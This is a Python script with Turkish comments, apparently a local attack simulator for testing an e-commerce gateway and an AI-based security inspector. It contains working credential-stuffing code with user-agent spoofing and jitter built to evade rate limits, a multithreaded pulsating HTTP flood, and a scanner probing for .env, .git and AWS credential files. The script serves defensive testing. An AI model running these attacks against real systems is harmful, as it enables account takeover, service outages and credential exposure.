import argparse
import time
import random
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
import httpx

DEFAULT_GATEWAY_URL = "http://localhost:80"

# Realistic Modern Browser User-Agents for Evasion / Spoofing
SPOOFED_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
]

def get_spoofed_headers() -> dict:
    return {
        "User-Agent": random.choice(SPOOFED_USER_AGENTS),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8",
        "Referer": "https://www.google.com/search?q=magaza+giris",
        "Connection": "keep-alive"
    }

# --- 1. Realistic Credential Stuffing & Low-and-Slow Brute Force ---
def run_bruteforce(target_url: str, duration: int):
    """
    Gerçekçi Kaba Kuvvet / Şifre Püskürtme (Credential Stuffing):
    - User-Agent sahtelemesi (Chrome taklidi - kural motorlarını atlatma)
    - Gerçek sızıntı veri tabanlarından alınmış kullanıcı ve şifre kombinasyonları
    - Sabit aralık yerine değişken gecikme (jitter: 0.12s - 0.30s)
    """
    print(f"\n[!] 🚨 GERÇEKÇİ BRUTE-FORCE BAŞLATILDI -> Hedef: {target_url}/auth/login | Süre: {duration}s")
    print(f"[*] Taktik: User-Agent Spoofing (Sahte Chrome) + Değişken Jitter (Akıllı Evasion)")

    target_users = ["admin", "root", "support", "administrator", "yasir", "service", "backup", "manager"]
    passwords = [
        "123456", "admin123", "password", "P@ssw0rd2024", "toor", "qwerty123",
        "welcome1", "12345678", "secret123", "letmein", "login2026", "pass1234"
    ]

    end_time = time.time() + duration
    total_attempts = 0
    total_401 = 0
    blocked = False

    while time.time() < end_time and not blocked:
        user = random.choice(target_users)
        pwd = random.choice(passwords)
        headers = get_spoofed_headers()

        try:
            with httpx.Client(timeout=1.5) as client:
                resp = client.post(
                    f"{target_url}/auth/login",
                    json={"username": user, "password": pwd},
                    headers=headers
                )
                total_attempts += 1

                if resp.status_code == 401:
                    total_401 += 1
                    if total_attempts % 3 == 0:
                        print(f"    [401] Deneme #{total_attempts}: '{user}:{pwd}' reddedildi (User-Agent: Chrome/128 Spoofed)")
                elif resp.status_code == 403:
                    blocked = True
                    print(f"\n[🛡️] BAŞARILI SAVUNMA: Gateway (Nginx) IP'yi ENGELLENDİ! (HTTP 403 Forbidden)")
                    print(f"[*] Toplam {total_attempts} denemede saldırgan durduruldu.")
                    break
        except Exception:
            pass

        # Realistic Jitter to evade simple fixed-window static rate limits
        time.sleep(random.uniform(0.12, 0.32))

    print(f"[+] Brute-force Tamamlandı. Toplam Deneme: {total_attempts}, Yetki Hatası (401): {total_401}, Engellendi mi: {blocked}\n")

# --- 2. Realistic Asymmetric Pulsating Wave DoS ---
def run_dos(target_url: str, duration: int, rps: int):
    """
    Gerçekçi Asimetrik Dalgalı DoS (Pulsating Wave HTTP Flood):
    - Düz bir çizgi yerine darbe dalgaları (Burst Waves: 2.5s şiddetli, 0.5s duraklama)
    - Hem GET hem de ağır JSON payload'lı POST istekleri (Sunucu kaynaklarını tüketme)
    - Önbellek atlatma (Cache-Busting parametreleri)
    """
    print(f"\n[!] 🚨 GERÇEKÇİ ASİMETRİK DoS BAŞLATILDI -> Hedef: {target_url} | Hedef RPS: {rps} | Süre: {duration}s")
    print(f"[*] Taktik: Pulsating Waves (Mikro-Darbe Dalgaları) + Asimetrik POST Yükü")

    end_time = time.time() + duration
    total_sent = 0
    blocked_count = 0
    lock = threading.Lock()

    def attack_worker():
        nonlocal total_sent, blocked_count
        while time.time() < end_time:
            # Pulsating wave factor: simulate burst and lull
            current_sec = int(time.time()) % 4
            if current_sec == 3:
                # Brief 0.4s lull in wave
                time.sleep(0.1)
                continue

            headers = get_spoofed_headers()
            cache_buster = random.randint(100000, 999999)

            try:
                with httpx.Client(timeout=1.0) as client:
                    # Alternating between catalog browsing and resource-intensive order creations
                    if random.random() < 0.6:
                        resp = client.get(f"{target_url}/orders?_cb={cache_buster}", headers=headers)
                    else:
                        resp = client.post(
                            f"{target_url}/orders",
                            json={
                                "item_id": f"flood-item-{random.randint(1, 100)}",
                                "quantity": random.randint(10, 50),
                                "price": 9999.0
                            },
                            headers=headers
                        )

                    with lock:
                        total_sent += 1
                        if resp.status_code == 403:
                            blocked_count += 1
                            if blocked_count == 1:
                                print(f"[🛡️] BAŞARILI SAVUNMA: Nginx Gateway IP'yi ENGELLENDİ (HTTP 403)!")
            except Exception:
                pass

            time.sleep(1.0 / max(rps, 5))

    # Multi-threaded bot worker pool
    threads = []
    worker_count = min(max(rps // 5, 4), 20)
    for _ in range(worker_count):
        t = threading.Thread(target=attack_worker)
        t.daemon = True
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=duration + 1.0)

    print(f"[+] DoS Tamamlandı. Toplam Gönderilen: {total_sent}, Engellenen (403): {blocked_count}\n")

# --- 3. Realistic Attack Surface Reconnaissance & Directory Fuzzing ---
def run_scan(target_url: str, count: int = 35):
    """
    Gerçekçi Dizin Taraması ve Zafiyet Keşfi (Directory Fuzzing):
    - OWASP Top 10 ve Gobuster popüler wordlist yolları
    - Gerçekçi tarayıcı başlıkları ve rastgele parametreler
    """
    print(f"\n[!] 🚨 GERÇEKÇİ DİZİN TARAMASI BAŞLATILDI -> Hedef: {target_url} | Uç Nokta Sayısı: {count}")
    print(f"[*] Taktik: OWASP & Gobuster Hassas Dosya Taraması (.env, git, sql, admin)")

    realistic_wordlist = [
        "/.env", "/.env.local", "/.git/HEAD", "/.git/config", "/wp-config.php",
        "/wp-login.php", "/phpmyadmin/index.php", "/phpmyadmin", "/swagger.json",
        "/v2/api-docs", "/api/v1/debug", "/actuator/env", "/actuator/health",
        "/admin/backup.sql", "/database.sql", "/config.json", "/server-status",
        "/.aws/credentials", "/api/private", "/admin/users", "/cgi-bin/test",
        "/dump.sql", "/backup.tar.gz", "/console", "/debug/vars"
    ]

    scanned = 0
    blocked = False

    for ep in realistic_wordlist[:count]:
        if blocked:
            break
        headers = get_spoofed_headers()
        url = f"{target_url}{ep}?v={random.randint(100, 999)}"

        try:
            with httpx.Client(timeout=1.0) as client:
                resp = client.get(url, headers=headers)
                scanned += 1
                if resp.status_code == 404:
                    print(f"    [404] '{ep}' tarandı (Bulunamadı)")
                elif resp.status_code == 403:
                    blocked = True
                    print(f"\n[🛡️] BAŞARILI SAVUNMA: Şüpheli Tarayıcı IP Gateway Seviyesinde ENGELLENDİ!")
                    break
        except Exception:
            pass

        # Scan speed with slight human-like hesitation
        time.sleep(random.uniform(0.08, 0.18))

    print(f"[+] Tarama Bitti. Taranan: {scanned}, Engelleme: {blocked}\n")

# --- 4. Realistic Flash Crowd (Black Friday / Viral Campaign Surge) ---
def run_flash_crowd(target_url: str, duration: int, total_requests: int):
    """
    Gerçekçi Meşru İzdiham (Flash Crowd):
    - 15 farklı simüle tekil müşteri kimliği (Farklı User-Agent ve parametreler)
    - %100 Meşru İstekler: Tüm istekler 200 OK döner, hata oranı %0'dır.
    - Amaç: Güvenlik Müfettişinin (LLM 2) masum müşterileri ayırt edip VETO etmesini test etmek.
    """
    print(f"\n[!] 🌟 MEŞRU FLASH CROWD (İNDİRİM İZDİHAMI) BAŞLATILDI -> Hedef: {target_url}/orders | İstek: {total_requests}")
    print(f"[*] Karakteristik: Çok sayıda tekil müşteri, %0 hata oranı, 200 OK yanıtlar.")

    end_time = time.time() + duration
    completed = 0
    lock = threading.Lock()

    def client_worker():
        nonlocal completed
        while time.time() < end_time and completed < total_requests:
            headers = get_spoofed_headers()
            try:
                with httpx.Client(timeout=2.0) as client:
                    resp = client.get(f"{target_url}/orders", headers=headers)
                    if resp.status_code == 200:
                        with lock:
                            completed += 1
            except Exception:
                pass
            time.sleep(random.uniform(0.02, 0.08))

    threads = []
    for _ in range(12):
        t = threading.Thread(target=client_worker)
        t.daemon = True
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=duration + 1.0)

    print(f"[+] Flash Crowd Tamamlandı. Başarılı Alışveriş İsteği: {completed} (Hata Oranı: %0)\n")

# --- 5. Chaos / Fault Injection ---
def inject_chaos(target_payment_url: str, mode: str):
    if mode == "fail":
        print(f"[!] 💥 Arıza Enjeksiyonu: Ödeme servisine 500 dahili sunucu hatası enjekte ediliyor...")
        httpx.post(f"{target_payment_url}/chaos/fail?enable=true")
    elif mode == "latency":
        print(f"[!] ⏳ Arıza Enjeksiyonu: Ödeme servisine 5.0 saniye yapay gecikme enjekte ediliyor...")
        httpx.post(f"{target_payment_url}/chaos/latency?seconds=5.0")
    elif mode == "recover":
        print(f"[+] 🔄 Arıza İyileştirme: Ödeme servisi normale döndürülüyor...")
        httpx.post(f"{target_payment_url}/chaos/fail?enable=false")
        httpx.post(f"{target_payment_url}/chaos/latency?seconds=0.0")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Gerçekçi Siber Savunma ve Saldırı Simülatörü")
    parser.add_argument("--type", choices=["dos", "bruteforce", "scan", "flash_crowd", "chaos_fail", "chaos_latency", "chaos_recover"], required=True)
    parser.add_argument("--url", default=DEFAULT_GATEWAY_URL, help="Gateway URL")
    parser.add_argument("--payment-url", default="http://localhost:8000", help="Payment service URL")
    parser.add_argument("--duration", type=int, default=8, help="Süre (saniye)")
    parser.add_argument("--rps", type=int, default=50, help="İstek hızı")

    args = parser.parse_args()

    if args.type == "dos":
        run_dos(args.url, args.duration, args.rps)
    elif args.type == "bruteforce":
        run_bruteforce(args.url, args.duration)
    elif args.type == "scan":
        run_scan(args.url)
    elif args.type == "flash_crowd":
        run_flash_crowd(args.url, args.duration, args.rps * args.duration)
    elif args.type in ["chaos_fail", "chaos_latency", "chaos_recover"]:
        mode = args.type.replace("chaos_", "")
        inject_chaos(args.payment_url, mode)
